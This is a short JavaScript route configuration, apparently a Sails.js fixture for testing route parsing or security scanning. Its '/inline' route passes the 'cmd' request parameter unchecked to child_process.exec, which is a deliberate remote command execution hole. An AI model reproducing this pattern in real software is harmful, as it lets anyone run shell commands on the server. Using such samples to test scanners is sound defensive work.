const inlineExec = require('child_process').exec

module.exports.routes = {
  'GET /user/:id': 'UserController.findOne',
  'POST /user/create': { controller: 'UserController', action: 'create' },
  'GET /user/all': 'UserController.dumpAll',
  'GET /search': 'search',
  'GET /user/find-one': { action: 'user/find-one', cors: true },
  'GET /legacy': '/login',
  'GET /disabled': false,
  'GET /inline': {
    fn: function (req, res) {
      const cmd = req.param('cmd')
      inlineExec(cmd)
      return res.ok()
    },
  },
}
